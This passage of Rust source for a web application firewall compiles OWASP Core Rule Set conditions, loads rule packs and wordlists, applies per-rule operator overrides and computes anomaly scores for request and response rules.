            self.summary.severity_defaulted.push(rule.id.clone());
            Severity::Critical
        });
        let action = RuleAction::parse(&rule.action).unwrap_or_else(|| {
            self.summary.action_defaulted.push(rule.id.clone());
            RuleAction::Score
        });

        // A file that predates `crs_id` still yields the upstream id, because
        // the converter has always written it into `id` as `CRS-<n>`.
        let crs_id = rule
            .crs_id
            .or_else(|| rule.id.strip_prefix("CRS-").and_then(|n| n.parse::<u32>().ok()));

        let split = RuleSplit::of(&head, &chain);
        Ok(CompiledRule {
            id: rule.id,
            crs_id,
            name: rule.name,
            paranoia: rule.paranoia,
            head,
            chain,
            severity,
            action,
            split,
        })
    }

    /// Compile one condition — the head or one chain link.
    ///
    /// `bound_captures` is the number of `tx:` slots the preceding conditions
    /// bound (0 when nothing captured yet); it is updated in place when this
    /// condition declares `capture`.
    #[allow(clippy::too_many_arguments)]
    fn compile_condition(
        &mut self,
        position: &str,
        field_name: &str,
        operator: &str,
        value: &YamlValue,
        transform: &[String],
        multi_match: bool,
        negate: bool,
        capture: bool,
        bound_captures: &mut usize,
    ) -> Result<Condition, RejectReason> {
        // Validate the field *before* the operator: an unreadable field makes
        // the condition unevaluable no matter which matcher it asks for.
        let field =
            parse_cond_field(field_name).ok_or_else(|| RejectReason::UnsupportedField(field_name.to_owned()))?;
        if let CondField::Capture(index) = field
            && usize::from(index) >= *bound_captures
        {
            return Err(RejectReason::UnresolvedCapture {
                position: position.to_owned(),
                index,
            });
        }

        // The transformation chain is resolved before the matcher: a rule whose
        // pattern was written against a value this engine cannot produce is not
        // a rule this engine can enforce, whatever its operator.
        let transform = self.transform_chain(position, transform)?;

        // Scalar comparisons stay restricted to single-valued request fields.
        if let CondField::Request(request_field) = &field
            && matches!(operator, "equals" | "not_in" | "not_in_policy" | "gt" | "lt")
            && !request_field.is_scalar()
        {
            return Err(RejectReason::NonScalarField {
                operator: operator.to_owned(),
                field: field_name.to_owned(),
            });
        }

        let operand = |op: &str| -> Result<Operand, RejectReason> {
            let raw = str_value(value, op)?;
            Operand::parse(raw).ok_or_else(|| RejectReason::InvalidValueType {
                operator: op.to_owned(),
                expected: "literal or %{TX.N} / %{REQUEST_HEADERS.HOST} macro",
            })
        };

        let matcher = match operator {
            "regex" => {
                let pattern = str_value(value, operator)?;
                let ascii = ascii_classes::rewrite(pattern).map_err(|e| match e {
                    // The pattern does not parse: report it as `regex` does.
                    ascii_classes::AsciiClassError::Parse(err) => {
                        RejectReason::InvalidRegex(Regex::new(pattern).err().map_or(err, |e| e.to_string()))
                    }
                    other => RejectReason::AsciiClasses(other.to_string()),
                })?;
                if ascii.is_some() {
                    self.summary.ascii_class_patterns = self.summary.ascii_class_patterns.saturating_add(1);
                }
                Regex::new(ascii.as_deref().unwrap_or(pattern))
                    .map(CompiledMatcher::Regex)
                    .map_err(|e| match ascii {
                        Some(_) => RejectReason::AsciiClasses(e.to_string()),
                        None => RejectReason::InvalidRegex(e.to_string()),
                    })?
            }
            "contains" => CompiledMatcher::Contains(operand(operator)?),
            "equals" => CompiledMatcher::Equals(operand(operator)?),
            "starts_with" => CompiledMatcher::StartsWith(operand(operator)?),
            "ends_with" => CompiledMatcher::EndsWith(operand(operator)?),
            "contains_any" => CompiledMatcher::MultiPattern(build_phrase_set(value, operator)?),
            "pm_from_file" => {
                let file = str_value(value, operator)?;
                CompiledMatcher::MultiPattern(self.wordlist(file)?)
            }
            "not_in" => {
                let YamlValue::List(list) = value else {
                    return Err(RejectReason::InvalidValueType {
                        operator: operator.to_owned(),
                        expected: "list of strings",
                    });
                };
                CompiledMatcher::NotIn(list.clone())
            }
            "not_in_policy" => {
                let list = str_value(value, operator)?;
                CompiledMatcher::NotInPolicy(PolicyMatcher::new(PolicyList::parse(list).ok_or_else(|| {
                    RejectReason::InvalidValueType {
                        operator: operator.to_owned(),
                        expected: "request_content_type or request_content_type_charset",
                    }
                })?))
            }
            "gt" => CompiledMatcher::Gt(int_value(value, operator)?),
            "lt" => CompiledMatcher::Lt(int_value(value, operator)?),
            "detect_sqli" | "@detectSQLi" => CompiledMatcher::DetectSqli,
            "detect_xss" | "@detectXSS" => CompiledMatcher::DetectXss,
            other => return Err(RejectReason::UnsupportedOperator(other.to_owned())),
        };

        // A macro operand may only name a capture an earlier condition bound.
        if let Some(highest) = match &matcher {
            CompiledMatcher::Contains(operand)
            | CompiledMatcher::Equals(operand)
            | CompiledMatcher::StartsWith(operand)
            | CompiledMatcher::EndsWith(operand) => operand.max_capture(),
            _ => None,
        } && usize::from(highest) >= *bound_captures
        {
            return Err(RejectReason::UnresolvedCapture {
                position: position.to_owned(),
                index: highest,
            });
        }

        // A header count is 0 or 1 in this engine (repeated headers are folded
        // into one entry), so a comparison against anything else — or with any
        // other operator — could never be reached and is refused instead of
        // shipping a rule that never fires.
        if let CondField::Request(Field::HeaderCount(_)) = &field {
            let reachable = match &matcher {
                CompiledMatcher::Equals(operand) => matches!(operand.literal(), Some("0" | "1")),
                CompiledMatcher::Gt(0) => true,
                _ => false,
            };
            if !reachable {
                return Err(RejectReason::InvalidValueType {
                    operator: operator.to_owned(),
                    expected: "`equals` against '0' or '1', or `gt` '0' (a header count is presence-only here)",
                });
            }
        }

        if capture {
            let CompiledMatcher::Regex(re) = &matcher else {
                return Err(RejectReason::CaptureWithoutRegex {
                    position: position.to_owned(),
                });
            };
            *bound_captures = re.captures_len();
        }

        Ok(Condition {
            field,
            matcher,
            transform,
            multi_match,
            negate,
            capture,
        })
    }

    /// Resolve a `pm_from_file` wordlist to a shared automaton.
    fn wordlist(&mut self, file: &str) -> Result<Arc<AhoCorasick>, RejectReason> {
        let reject = |error: String| RejectReason::DataFile {
            file: file.to_owned(),
            error,
        };

        // The name comes from a YAML file on disk: keep it a plain file name so
        // a rule can never reach outside the rule set's data directory.
        if file.is_empty() || file.contains('/') || file.contains('\\') || file.contains("..") {
            return Err(reject("not a plain file name".to_owned()));
        }

        if let Some(cached) = self.wordlists.get(file) {
            return cached.clone().map_err(reject);
        }

        let Some(dir) = self.data_dir.as_ref() else {
            return Err(reject("this rule source has no associated data directory".to_owned()));
        };

        let outcome = build_wordlist(&dir.join(file));
        self.wordlists.insert(file.to_owned(), outcome.clone());
        outcome.map_err(reject)
    }

    /// Split the compiled rules into the request pipeline and the response
    /// pipeline and hand both to the check.
    ///
    /// The partition happens once, at load time, so neither hot path ever walks
    /// a rule it structurally cannot evaluate: the request phase does not pay
    /// for the 58 `RESPONSE-95x` rules and the response phase does not pay for
    /// the ~200 request ones.
    fn finish(self, origin: &str) -> OWASPCheck {
        self.summary.report(origin);
        let mut rules = Vec::with_capacity(self.rules.len());
        let mut meta = Vec::with_capacity(self.rules.len());
        let mut response_rules = Vec::new();
        let mut response_meta = Vec::new();
        for (rule, rule_meta) in self.rules {
            if rule.reads_response() {
                response_rules.push(rule);
                response_meta.push(rule_meta);
            } else {
                rules.push(rule);
                meta.push(rule_meta);
            }
        }
        let by_id = build_rule_index(&rules, &response_rules);
        let pack = RulePackInfo::inline(&self.summary, rules.len().saturating_add(response_rules.len()));
        OWASPCheck {
            rules,
            response_rules,
            meta,
            response_meta,
            by_id,
            overrides: ArcSwapOption::empty(),
            summary: self.summary,
            pack,
            scoring: AnomalyScoring::default(),
            audit: None,
            generation: NEXT_GENERATION.fetch_add(1, Ordering::Relaxed),
            head_hasher: RandomState::new(),
        }
    }
}

/// Map every accepted spelling of a rule id onto its position.
///
/// Both the engine id (`CRS-942100`) and the bare upstream number (`942100`)
/// resolve, because an operator reading a CRS advisory has the number and an
/// operator reading our own logs has the prefixed form; requiring the right one
/// would make `rules disable 942100` a silent no-op.
///
/// A duplicate id is refused rather than overwritten: with two rules answering
/// to one name an override would apply to whichever the loader happened to see
/// first, which is the sort of ambiguity that is only ever discovered during an
/// incident.
fn build_rule_index(rules: &[CompiledRule], response_rules: &[CompiledRule]) -> HashMap<Box<str>, RuleIndex> {
    let mut by_id: HashMap<Box<str>, Option<RuleIndex>> = HashMap::new();
    for (response, list) in [(false, rules), (true, response_rules)] {
        for (position, rule) in list.iter().enumerate() {
            let index = RuleIndex { response, position };
            let mut keys = vec![Box::<str>::from(rule.id.as_str())];
            if let Some(crs_id) = rule.crs_id {
                keys.push(Box::from(crs_id.to_string().as_str()));
            }
            for key in keys {
                match by_id.entry(key) {
                    std::collections::hash_map::Entry::Vacant(slot) => {
                        slot.insert(Some(index));
                    }
                    std::collections::hash_map::Entry::Occupied(mut slot) => {
                        if slot.get() != &Some(index) {
                            warn!(
                                "duplicate OWASP rule id {:?} in the loaded rule set — per-rule \
                                 overrides naming it are ambiguous and will be refused",
                                slot.key()
                            );
                            slot.insert(None);
                        }
                    }
                }
            }
        }
    }
    by_id
        .into_iter()
        .filter_map(|(key, index)| index.map(|index| (key, index)))
        .collect()
}

fn str_value<'a>(value: &'a YamlValue, operator: &str) -> Result<&'a str, RejectReason> {
    match value {
        YamlValue::Str(s) => Ok(s.as_str()),
        YamlValue::List(_) | YamlValue::Int(_) => Err(RejectReason::InvalidValueType {
            operator: operator.to_owned(),
            expected: "string",
        }),
    }
}

fn int_value(value: &YamlValue, operator: &str) -> Result<i64, RejectReason> {
    match value {
        YamlValue::Int(n) => Ok(*n),
        YamlValue::Str(_) | YamlValue::List(_) => Err(RejectReason::InvalidValueType {
            operator: operator.to_owned(),
            expected: "integer",
        }),
    }
}

/// Build the Aho-Corasick automaton for a `contains_any` (`@pm`) phrase set.
///
/// Accepts the CRS form (one whitespace-separated string of phrases) and a
/// YAML list of phrases.
fn build_phrase_set(value: &YamlValue, operator: &str) -> Result<Arc<AhoCorasick>, RejectReason> {
    let phrases: Vec<&str> = match value {
        YamlValue::Str(s) => s.split_whitespace().collect(),
        YamlValue::List(list) => list.iter().map(String::as_str).filter(|s| !s.is_empty()).collect(),
        YamlValue::Int(_) => {
            return Err(RejectReason::InvalidValueType {
                operator: operator.to_owned(),
                expected: "string or list of strings",
            });
        }
    };
    if phrases.is_empty() {
        return Err(RejectReason::PatternSet("no phrases".to_owned()));
    }
    build_automaton(&phrases).map_err(RejectReason::PatternSet)
}

/// Read a CRS `.data` wordlist and compile it into an automaton.
///
/// Blank lines and `#` comments are skipped and every entry is trimmed, which
/// is how `ModSecurity` reads `@pmFromFile` lists.
fn build_wordlist(path: &Path) -> WordlistResult {
    let content = std::fs::read_to_string(path).map_err(|e| format!("cannot read {}: {e}", path.display()))?;
    let patterns: Vec<&str> = content
        .lines()
        .map(str::trim)
        .filter(|line| !line.is_empty() && !line.starts_with('#'))
        .collect();
    if patterns.is_empty() {
        return Err(format!("{} contains no usable patterns", path.display()));
    }
    debug!("OWASP CRS wordlist {} → {} patterns", path.display(), patterns.len());
    build_automaton(&patterns).map_err(|e| format!("{}: {e}", path.display()))
}

/// `MatchKind::Standard` is used because callers only need "does any phrase
/// occur"; ASCII case-insensitivity mirrors CRS's `t:lowercase` transform.
fn build_automaton(patterns: &[&str]) -> Result<Arc<AhoCorasick>, String> {
    AhoCorasickBuilder::new()
        .match_kind(MatchKind::Standard)
        .ascii_case_insensitive(true)
        .build(patterns)
        .map(Arc::new)
        .map_err(|e| e.to_string())
}

// ── OWASPCheck ────────────────────────────────────────────────────────────────

/// WAF checker implementing a subset of the `OWASP` CRS.
pub struct OWASPCheck {
    /// Request-phase rules (`ModSecurity` `phase:1` / `phase:2`).
    rules: Vec<CompiledRule>,
    /// Response-phase rules (`phase:3` / `phase:4`) — every rule that reads
    /// `RESPONSE_BODY` or `RESPONSE_STATUS`. Held apart from [`Self::rules`] so
    /// neither pipeline walks the other's rules; see [`Loader::finish`].
    response_rules: Vec<CompiledRule>,
    /// Load-time metadata for [`Self::rules`], same order, same length.
    meta: Vec<RuleMeta>,
    /// Load-time metadata for [`Self::response_rules`], same order, same length.
    response_meta: Vec<RuleMeta>,
    /// Rule id (both spellings) → position, built once at load time. Used by the
    /// override loader and the admin API; never touched on the request path.
    by_id: HashMap<Box<str>, RuleIndex>,
    /// Operator overrides, published atomically by [`Self::load_overrides`].
    ///
    /// `None` — no override anywhere, which is the shipped state — costs the
    /// request path one wait-free atomic load and nothing else. See the module
    /// header of `checks/bot.rs` for why this is an `ArcSwap` and not a lock.
    overrides: ArcSwapOption<OverrideSnapshot>,
    summary: LoadSummary,
    /// Where the rules came from, their digest, and whether the pack is what
    /// the configuration asked for (A10).
    pack: RulePackInfo,
    /// Severity weights and the blocking threshold. Defaults to the upstream
    /// CRS v4.25.0 numbers; [`Self::with_config`] replaces them from the TOML.
    scoring: AnomalyScoring,
    /// Rule-hit audit log. `None` — the default and the shipped configuration —
    /// means nothing is recorded and the check behaves exactly as it did before
    /// the log existed. See [`crate::audit_log`].
    audit: Option<Arc<AuditLogSink>>,
    /// Which compiled rule list this is, process-wide ([`NEXT_GENERATION`]),
    /// so a [`CrsHeadMemo`] filled by one rule list is never read for another.
    generation: u64,
    /// Keys [`Self::head_fingerprint`]: random per check, fixed for its life.
    head_hasher: RandomState,
}

/// The generation the next [`OWASPCheck`] gets.
static NEXT_GENERATION: AtomicU64 = AtomicU64::new(0);

impl OWASPCheck {
    /// Load the rule pack `cfg` selects and apply its scoring and policy
    /// settings — the one constructor the engine and the CLI use (A10).
    ///
    /// `rule_pack = "crs"` reads the directory at `cfg.rules_dir`, which
    /// `waf_common::load_config` has already resolved against the
    /// configuration file; the working directory plays no part. A directory
    /// that is not configured, cannot be read, or yields no rule leaves the
    /// CRS **empty** — it is not replaced by the minimal pack — and the pack
    /// reports [`RulePackStatus::Missing`], which the readiness probe turns
    /// into 503. The other ~17 detection phases keep running either way, so a
    /// configuration defect is loud but never an outage. `rule_pack =
    /// "minimal"` is the only way to get the minimal pack.
    ///
    /// The pack's identity — path, digest, compiled and rejected counts,
    /// status — is written to the log here.
    pub fn from_config(cfg: &OwaspConfig) -> Self {
        let check = match cfg.rule_pack {
            RulePack::Minimal => Self::minimal(),
            RulePack::Crs => cfg
                .rules_dir
                .as_deref()
                .map_or_else(Self::unconfigured, Self::from_directory),
        };
        check.pack.announce(
            check.request_rule_count(),
            check.response_rule_count(),
            check.summary.rejected.len(),
        );
        check.with_config(cfg)
    }

    /// The minimal pack compiled into the binary: three rules (a method
    /// allowlist, a 10 MB body ceiling and `Log4Shell`), no CRS coverage.
    pub fn minimal() -> Self {
        let mut check = Self::from_yaml_at(EMBEDDED_RULES_YAML, EMBEDDED_ORIGIN, None);
        check.summary.used_embedded_fallback = true;
        check.pack = RulePackInfo::minimal(EMBEDDED_RULES_YAML);
        check
    }

    /// No rule pack configured: an empty CRS, reported missing.
    fn unconfigured() -> Self {
        let mut check = Loader::new(None).finish("<no rule pack configured>");
        check.pack = RulePackInfo::unconfigured();
        check
    }

    /// Load all `.yaml` files from a directory, merging their rule lists.
    ///
    /// `pm_from_file` wordlists are resolved against `<dir>/data/`.  Files are
    /// visited in sorted order so first-match rule precedence does not depend
    /// on filesystem iteration order.
    pub fn from_directory(dir: &Path) -> Self {
        let mut loader = Loader::new(Some(dir.join(DATA_SUBDIR)));

        match std::fs::read_dir(dir) {
            Ok(entries) => {
                let mut paths: Vec<PathBuf> = entries
                    .flatten()
                    .map(|entry| entry.path())
                    .filter(|path| path.extension().and_then(OsStr::to_str) == Some("yaml"))
                    .collect();
                paths.sort();
                for path in paths {
                    let label = path.display().to_string();
                    match std::fs::read_to_string(&path) {
                        Ok(content) => loader.add_source(&label, &content),
                        Err(e) => loader.push_source_error(label, e.to_string()),
                    }
                }
            }
            Err(err) => loader.push_source_error(dir.display().to_string(), err.to_string()),
        }

        let mut check = loader.finish(&dir.display().to_string());
        check.pack = RulePackInfo::directory(
            dir,
            &check.summary,
            check.request_rule_count(),
            check.response_rule_count(),
        );
        check
    }

    /// Create from a YAML string (single-document, `RuleSet` format).
    ///
    /// `pm_from_file` rules are rejected (no data directory is associated with
    /// an in-memory source); use [`Self::from_yaml_with_data_dir`] to supply
    /// one.
    pub fn from_yaml(yaml: &str) -> Self {
        Self::from_yaml_at(yaml, INLINE_ORIGIN, None)
    }

    /// Like [`Self::from_yaml`], but resolves `pm_from_file` wordlists against
    /// `data_dir`.
    pub fn from_yaml_with_data_dir(yaml: &str, data_dir: &Path) -> Self {
        Self::from_yaml_at(yaml, INLINE_ORIGIN, Some(data_dir.to_path_buf()))
    }

    fn from_yaml_at(yaml: &str, origin: &str, data_dir: Option<PathBuf>) -> Self {
        let mut loader = Loader::new(data_dir);
        loader.add_source(origin, yaml);
        loader.finish(origin)
    }

    /// Load a single YAML rule file. An unreadable file is recorded as a
    /// source error and yields an empty rule set; nothing is substituted.
    pub fn from_file(path: &Path) -> Self {
        match std::fs::read_to_string(path) {
            Ok(content) => {
                debug!("Loading OWASP rules from {}", path.display());
                Self::from_yaml_at(
                    &content,
                    &path.display().to_string(),
                    path.parent().map(Path::to_path_buf),
                )
            }
            Err(e) => {
                let mut loader = Loader::new(None);
                loader.push_source_error(path.display().to_string(), e.to_string());
                loader.finish(&path.display().to_string())
            }
        }
    }

    /// Number of rules that are actually enforced, across both phases.  Rules
    /// declared in the source but rejected at load time are **not** counted.
    pub const fn rule_count(&self) -> usize {
        self.rules.len().saturating_add(self.response_rules.len())
    }

    /// Number of enforced **request-phase** rules.
    pub const fn request_rule_count(&self) -> usize {
        self.rules.len()
    }

    /// Number of enforced **response-phase** rules.
    ///
    /// This is what the gateway wiring tests before it registers the check as a
    /// [`ResponseCheck`]: with no response rule loaded there is nothing for the
    /// response pipeline to do, and registering anyway would turn on response
    /// buffering for no benefit.
    pub const fn response_rule_count(&self) -> usize {
        self.response_rules.len()
    }

    /// Full account of the last load — declared vs. enforced counts, rejection
    /// reasons and affected rule ids, and unreadable sources.
    pub const fn load_summary(&self) -> &LoadSummary {
        &self.summary
    }

    /// The identity and status of the loaded rule pack (A10).
    pub const fn pack(&self) -> &RulePackInfo {
        &self.pack
    }

    // ── Operator overrides ────────────────────────────────────────────────────

    /// Replace the operator override layer, atomically.
    ///
    /// In-flight requests finish against the previous snapshot and the next one
    /// picks up the new states; no request ever observes a half-built table and
    /// no request ever waits for this call. Nothing is recompiled — an override
    /// only changes how an already-compiled rule is *treated*, which is the
    /// whole reason per-rule enable/disable is affordable here and is not in
    /// `checks/bot.rs`, where the signatures live in one merged `RegexSet`.
    ///
    /// Ids that name no loaded rule are reported in the returned
    /// [`OverrideLoadReport`] rather than dropped, because a typo that silently
    /// does nothing is exactly how an operator ends up believing a rule is off.
    pub fn load_overrides(&self, specs: &[RuleOverrideSpec]) -> OverrideLoadReport {
        if specs.is_empty() {
            let had = self.overrides.swap(None).is_some();
            if had {
                info!("OWASP CRS rule overrides cleared: every loaded rule is back to its declared action");
            }
            return OverrideLoadReport::default();
        }

        let mut report = OverrideLoadReport::default();
        let mut global = RuleStates::active(self.rules.len(), self.response_rules.len());
        // Host rows are applied on top of the global layer, so a host-scoped
        // `enabled = true` can cancel a global disable. That layering is
        // resolved here, once, rather than on every request.
        let mut host_specs: HashMap<&str, Vec<(RuleIndex, RuleState)>> = HashMap::new();

        for spec in specs {
            let Some(index) = self.by_id.get(spec.rule_id.trim()).copied() else {
                report.unknown_rule_ids.push(spec.rule_id.clone());
                continue;
            };
            report.applied = report.applied.saturating_add(1);
            match spec.host_code.as_deref() {
                None => global.set(index, spec.state),
                Some(host) => host_specs.entry(host).or_default().push((index, spec.state)),
            }
        }

        let per_host: HashMap<String, RuleStates> = host_specs
            .into_iter()
            .map(|(host, entries)| {
                let mut states = global.clone();
                for (index, state) in entries {
                    states.set(index, state);
                }
                (host.to_owned(), states)
            })
            .collect();

        report.hosts = per_host.len();
        let (disabled, log_only) =
            per_host
                .values()
                .chain(std::iter::once(&global))
                .fold((0usize, 0usize), |(d, l), states| {
                    let (sd, sl) = states.counts();
                    (d.max(sd), l.max(sl))
                });
        report.disabled = disabled;
        report.log_only = log_only;

        if report.disabled > 0 {
            warn!(
                "OWASP CRS rule overrides applied: {} rule(s) are now DISABLED and are not evaluated \
                 at all — each one is a detection the WAF no longer performs. {} rule(s) are \
                 log-only (recorded, no anomaly score). {} host-scoped scope(s).",
                report.disabled, report.log_only, report.hosts
            );
        } else {
            info!(
                "OWASP CRS rule overrides applied: {} override(s), {} log-only, {} host-scoped scope(s)",
                report.applied, report.log_only, report.hosts
            );
        }
        if !report.unknown_rule_ids.is_empty() {
            warn!(
                "{} rule override(s) name ids that are not in the loaded rule set and do nothing: {}",
                report.unknown_rule_ids.len(),
                report.unknown_rule_ids.join(", ")
            );
        }

        self.overrides
            .store(Some(Arc::new(OverrideSnapshot { global, per_host })));
        report
    }

    /// `true` when `rule_id` (either spelling) names a rule in the loaded set.
    ///
    /// The admin API and the CLI call this before writing a row, so an override
    /// for a rule that does not exist is a `400` the operator can act on rather
    /// than a row that quietly never applies.
    #[must_use]
    pub fn knows_rule(&self, rule_id: &str) -> bool {
        self.by_id.contains_key(rule_id.trim())
    }

    /// Every enforced rule with the state in force for `host_code`, in load
    /// order (request phase first, then response phase).
    ///
    /// `None` asks for the global layer — the states a host with no rows of its
    /// own is governed by.
    #[must_use]
    pub fn registry(&self, host_code: Option<&str>) -> Vec<RuleDescriptor> {
        let guard = self.overrides.load();
        let states = guard
            .as_ref()
            .map(|snapshot| host_code.map_or(&snapshot.global, |code| snapshot.for_host(code)))
            .map(|states| (states.request.as_ref(), states.response.as_ref()));

        let halves = [
            ("request", &self.rules, &self.meta, states.map(|(req, _)| req)),
            (
                "response",
                &self.response_rules,
                &self.response_meta,
                states.map(|(_, resp)| resp),
            ),
        ];
        let mut out = Vec::with_capacity(self.rule_count());
        for (phase, rules, meta, phase_states) in halves {
            for (position, rule) in rules.iter().enumerate() {
                let state = phase_states.and_then(|s| s.get(position)).copied().unwrap_or_default();
                out.push(RuleDescriptor {
                    id: rule.id.clone(),
                    crs_id: rule.crs_id,
                    name: rule.name.clone(),
                    category: meta.get(position).map_or_else(String::new, |m| m.category.to_string()),
                    source: meta.get(position).map_or_else(String::new, |m| m.source.to_string()),
                    severity: rule.severity.label(),
                    score: match rule.action {
                        RuleAction::Score => self.scoring.score_for(rule.severity),
                        RuleAction::Deny | RuleAction::Log => 0,
                    },
                    paranoia: rule.paranoia,
                    phase,
                    declared_action: rule.action.label(),
                    state,
                });
            }
        }
        out
    }

    /// How many rules are disabled and how many are log-only in the global
    /// layer, for health reporting and the startup banner.
    #[must_use]
    pub fn override_counts(&self) -> (usize, usize) {
        self.overrides
            .load()
            .as_ref()
            .map_or((0, 0), |snapshot| snapshot.global.counts())
    }

    /// Install the operator-configured anomaly-scoring model and announce it.
    ///
    /// Kept separate from the constructors because they are infallible and run
    /// during engine wiring, before the TOML is threaded down. Consumes and
    /// returns `self` so the call site reads as one expression.
    ///
    /// Also installs the `[owasp]` request policy lists the `not_in_policy`
    /// rules read (CRS-920420, CRS-920480; B59): the allowed and refused
    /// media types and the allowed charsets.
    #[must_use]
    pub fn with_config(mut self, cfg: &OwaspConfig) -> Self {
        self.scoring = AnomalyScoring::from(cfg);
        let lists = Arc::new(PolicyLists::of(
            &cfg.allowed_request_content_types,
            &cfg.refused_request_content_types,
            &cfg.allowed_request_content_type_charsets,
        ));
        for rule in self.rules.iter_mut().chain(self.response_rules.iter_mut()) {
            for condition in std::iter::once(&mut rule.head).chain(rule.chain.iter_mut()) {
                if let CompiledMatcher::NotInPolicy(policy) = &mut condition.matcher {
                    policy.lists = Arc::clone(&lists);
                }
            }
        }
        for line in self.scoring_broadcast() {
            info!("{line}");
        }
        self
    }

    /// Attach the rule-hit audit log.
    ///
    /// Without this the check records nothing, which is the shipped
    /// configuration: `audit_log.enabled` defaults to `false` and the engine
    /// then never builds a sink to attach.
    #[must_use]
    pub fn with_audit_log(mut self, sink: Option<Arc<AuditLogSink>>) -> Self {
        self.audit = sink;
        self
    }

    /// Human-readable description of the active decision model, for the startup
    /// log.
    ///
    /// An operator reading this must be able to answer two questions without
    /// opening the rule set: *what does it take to get blocked*, and *which of
    /// my rules can do it on their own*. The second is the part that changes
    /// behaviour, so it is stated as a count per severity rather than implied.
    #[must_use]
    pub fn scoring_broadcast(&self) -> Vec<String> {
        if !self.scoring.enabled {
            return vec![format!(
                "OWASP CRS anomaly scoring DISABLED (owasp.anomaly_scoring=false): the first \
                 matching rule of {} blocks, regardless of its severity. This is STRICTER than \
                 upstream CRS and is a known false-positive source.",
                self.rule_count()
            )];
        }

        let mut alone = 0usize;
        let mut needs_help = 0usize;
        let mut by_severity: BTreeMap<&str, usize> = BTreeMap::new();
        for rule in &self.rules {
            *by_severity.entry(rule.severity.label()).or_default() += 1;
            if rule.action == RuleAction::Deny || self.scoring.blocks_alone(rule.severity) {
                alone += 1;
            } else {
                needs_help += 1;
            }
        }
        let breakdown = by_severity
            .iter()
            .map(|(label, count)| format!("{label}={count}"))
            .collect::<Vec<_>>()
            .join(" ");

        let mut lines = vec![
            format!(
                "OWASP CRS anomaly scoring ACTIVE: block when the inbound score reaches {} \
                 (critical=+{} error=+{} warning=+{} notice=+{}), matching upstream CRS 949110.",
                self.scoring.inbound_threshold,
                self.scoring.critical,
                self.scoring.error,
                self.scoring.warning,
                self.scoring.notice,
            ),
            format!(
                "OWASP CRS enforced request rules: {} ({breakdown}). {alone} reach the threshold \
                 alone and still block on a single match; {needs_help} now need corroboration from \
                 another rule in the same request.",
                self.rules.len(),
            ),
        ];

        // The response half is stated separately, and only when it exists,
        // because its threshold is a different number and an operator who reads
        // "threshold 5" and assumes it governs both directions has been misled.
        if self.response_rules.is_empty() {
            lines.push(
                "OWASP CRS response-phase rules: none loaded — the response inspection channel \
                 stays closed and no response is buffered."
                    .to_owned(),
            );
            return lines;
        }
        let condemn_alone = self
            .response_rules
            .iter()
            .filter(|rule| rule.action == RuleAction::Deny || self.scoring.condemns_alone(rule.severity))
            .count();
        lines.push(format!(
            "OWASP CRS response-phase rules: {} enforced, acting when the OUTBOUND score reaches \
             {} (upstream CRS 959100 — a DIFFERENT threshold from the inbound {}). {condemn_alone} \
             of them reach it on a single match.",
            self.response_rules.len(),
            self.scoring.outbound_threshold,
            self.scoring.inbound_threshold,
        ));
        lines
    }

    /// Evaluate every in-scope rule and return the score plus the rules that
    /// produced it, or the rule that denied outright.
    ///
    /// # Why this does not stop at the threshold
    ///
    /// Stopping as soon as `score >= threshold` cannot change the verdict —
    /// every contribution is non-negative, so the sum only grows — and it would
    /// be a real saving if the loop were normally cut short. It is not: traffic
    /// that matches nothing (all ordinary traffic) already walks the whole rule
    /// set today, because there is no match to return on. The short-circuit
    /// would therefore only ever fire on requests that are about to be blocked,
    /// where the marginal work is bounded by the same rule count the benign path
    /// already pays, and its cost is a truncated answer to "which rules did
    /// this?" — precisely the question an operator asks about a block.
    /// Upstream has the same property: CRS logs every rule that fired and
    /// evaluates 949110 afterwards.
    ///
    /// A `deny` rule *does* short-circuit, because there the verdict is settled
    /// and no further rule can add to it.
    fn evaluate<'r>(
        &'r self,
        view: &RequestView<'_>,
        paranoia: u8,
        states: Option<&[RuleState]>,
        memo: Option<&mut CrsHeadMemo>,
        deadline: Option<&mut CrsBodyDeadline<'_>>,
    ) -> Evaluation<'r> {
        self.evaluate_rules(&self.rules, view, paranoia, states, memo, deadline)
    }

    /// [`Self::evaluate`] over an explicit rule list, so the request and
    /// response pipelines share one scoring loop and cannot drift apart.
    ///
    /// `states`, when present, is the operator override table for this phase,
    /// indexed by the rule's position in `rules`. `None` — no override anywhere —
    /// is the shipped state and reduces the whole layer to one null check per
    /// rule against a value already in a register.
    ///
    /// `memo` is the request's [`CrsHeadMemo`] when `rules` is the request
    /// rule list and the caller keeps one across the request's evaluations;
    /// `None` evaluates every rule in full.
    ///
    /// `deadline` is the request's CRS body budget in a body window (B56),
    /// checked before every rule that is evaluated: once it is reached the
    /// loop stops, and the caller, which owns the deadline, decides what the
    /// partial result is worth. `None` evaluates every rule.
    fn evaluate_rules<'r>(
        &self,
        rules: &'r [CompiledRule],
        view: &RequestView<'_>,
        paranoia: u8,
        states: Option<&[RuleState]>,
        mut memo: Option<&mut CrsHeadMemo>,
        mut deadline: Option<&mut CrsBodyDeadline<'_>>,
    ) -> Evaluation<'r> {
        let mut score: u32 = 0;
        let mut contributions = Vec::new();

        for (position, rule) in rules.iter().enumerate() {
            let state = states.and_then(|s| s.get(position)).copied().unwrap_or_default();
            // Checked before `matches`: a disabled rule must cost a comparison,
            // not a regex.
            if state == RuleState::Disabled || rule.paranoia > paranoia {
                continue;
            }
            if deadline.as_deref_mut().is_some_and(CrsBodyDeadline::reached) {
                break;
            }
            if !rule.matches_memo(position, view, memo.as_deref_mut()) {
                continue;
            }
            // An override to log-only outranks the declared action, `deny`
            // included: "record this, do not act on it" is the whole request.
            let action = if state == RuleState::LogOnly {
                RuleAction::Log
            } else {
                rule.action
            };
            match action {
                RuleAction::Deny => {
                    // Everything recorded so far travels with the verdict: a
                    // log-only rule that matched before the deny is still
                    // something the operator asked to see.
                    contributions.push(Contribution {
                        id: &rule.id,
                        crs_id: rule.crs_id,
                        name: &rule.name,
                        severity: rule.severity,
                        score: 0,
                        scored: true,
                    });
                    return Evaluation::Denied { rule, contributions };
                }
                RuleAction::Log => {
                    debug!(
                        "OWASP rule {} matched with action=log: recorded, contributes no score ({})",
                        rule.id, rule.name
                    );
                    contributions.push(Contribution {
                        id: &rule.id,
                        crs_id: rule.crs_id,
                        name: &rule.name,
                        severity: rule.severity,
                        score: 0,
                        scored: false,
                    });
                }
                RuleAction::Score => {
                    let points = self.scoring.score_for(rule.severity);
                    score = score.saturating_add(points);
                    contributions.push(Contribution {
                        id: &rule.id,
                        crs_id: rule.crs_id,
                        name: &rule.name,
                        severity: rule.severity,
                        score: points,
                        scored: true,
                    });
                }
            }
        }

        Evaluation::Scored { score, contributions }
    }

